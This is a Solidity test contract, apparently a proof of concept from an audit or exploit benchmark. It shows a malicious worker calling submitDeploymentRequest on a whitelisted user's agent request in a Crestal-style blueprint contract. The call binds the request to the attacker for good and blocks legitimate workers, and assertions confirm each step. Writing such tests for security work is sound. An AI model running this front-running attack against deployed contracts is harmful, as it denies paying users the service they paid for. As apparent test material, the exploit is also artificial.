// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L06_r1 is ExhibitHarness {
    MockERC721 mockNFT;
    address userA; // whitelisted victim
    address userB; // second user for fresh probe
    address worker2; // legitimate worker
    address attacker; // malicious worker
    bytes32 projA;
    bytes32 reqA;

    function _setup() internal {
        userA = makeAddr("userA");
        userB = makeAddr("userB");
        worker2 = makeAddr("worker2");
        attacker = makeAddr("attackerWorker");
        mockNFT = new MockERC721();
        mockNFT.mint(userA, 1);
        blueprint.setNFTContractAddress(address(mockNFT));
        blueprint.addWhitelistAddress(userA);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
    }

    // whitelisted user creates an agent request (paid path equivalent: whitelist slot)
    function _whitelistRequest() internal {
        projA = bytes32(uint256(0xABC1));
        vm.startPrank(userA);
        reqA = blueprint.createAgentWithWhitelistUsers(
            projA, "ipfs://proposalA", address(0), "https://server.crestal.network", 1
        );
        vm.stopPrank();
    }

    // fresh unassigned request from another user, for the before-probe
    function _freshRequest() internal returns (bytes32 proj, bytes32 req) {
        proj = bytes32(uint256(0xDEF2));
        vm.startPrank(userB);
        req = blueprint.createProjectIDAndDeploymentRequest(proj, "ipfs://proposalB", "https://server.crestal.network");
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();
        _whitelistRequest();
        (bytes32 projB, bytes32 reqB) = _freshRequest();

        // BEFORE attack: legitimate worker claims a fresh unassigned request -> must succeed
        bytes memory dataB = abi.encodeCall(blueprint.submitDeploymentRequest, (projB, reqB));
        vm.prank(worker2);
        (bool okBefore,) = address(blueprint).call(dataB);
        _probe("workerClaimsFreshRequest", address(blueprint), dataB);
        assertTrue(okBefore, "probe before failed");

        // ATTACK: malicious worker captures the whitelisted user's paid agent request
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projA, reqA);

        // request is now permanently bound to attacker, status Pickup
        (BlueprintCore.Status st, address waddr) = blueprint.requestDeploymentStatus(reqA);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "not picked up");
        assertEq(waddr, attacker, "not bound to attacker");
        assertTrue(blueprint.isWhitelistUser(userA), "user still whitelisted but got nothing");

        // AFTER attack: fresh legitimate claim of the whitelisted user's request now reverts
        bytes memory dataA = abi.encodeCall(blueprint.submitDeploymentRequest, (projA, reqA));
        vm.prank(worker2);
        (bool okAfter,) = address(blueprint).call(dataA);
        _probe("workerClaimsFreshRequest", address(blueprint), dataA);
        assertFalse(okAfter, "legitimate worker could still claim");

        // victim cannot get service: no proof exists and none can ever be submitted by a real worker
        assertEq(bytes(blueprint.getDeploymentProof(reqA)).length, 0, "proof unexpectedly present");
    }
}
```